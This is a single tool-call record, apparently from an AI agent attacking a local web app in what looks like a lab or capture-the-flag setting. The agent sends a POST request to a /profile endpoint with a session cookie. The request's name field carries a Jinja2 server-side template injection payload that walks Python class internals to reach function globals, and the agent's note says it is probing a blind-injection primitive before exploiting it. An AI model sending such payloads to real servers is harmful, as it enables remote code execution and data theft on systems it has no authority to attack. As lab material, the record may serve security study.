# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回500则条件分支true触发属性访问异常，确认500/302布尔盲注原语可行","directly_call_identifier":"test_jinja2_conditional_500_via_attr_error","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","https":"auto","method":"POST","post-params":"name={% if ''.__class__.__mro__[1].__subclasses__() %}{{''.__class__.__mro__[1].__subclasses__()[0].__init__.__globals__}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"next_movements":[{"id":"ssti_blind_exploit_via_500","op":"doing"}]}
```

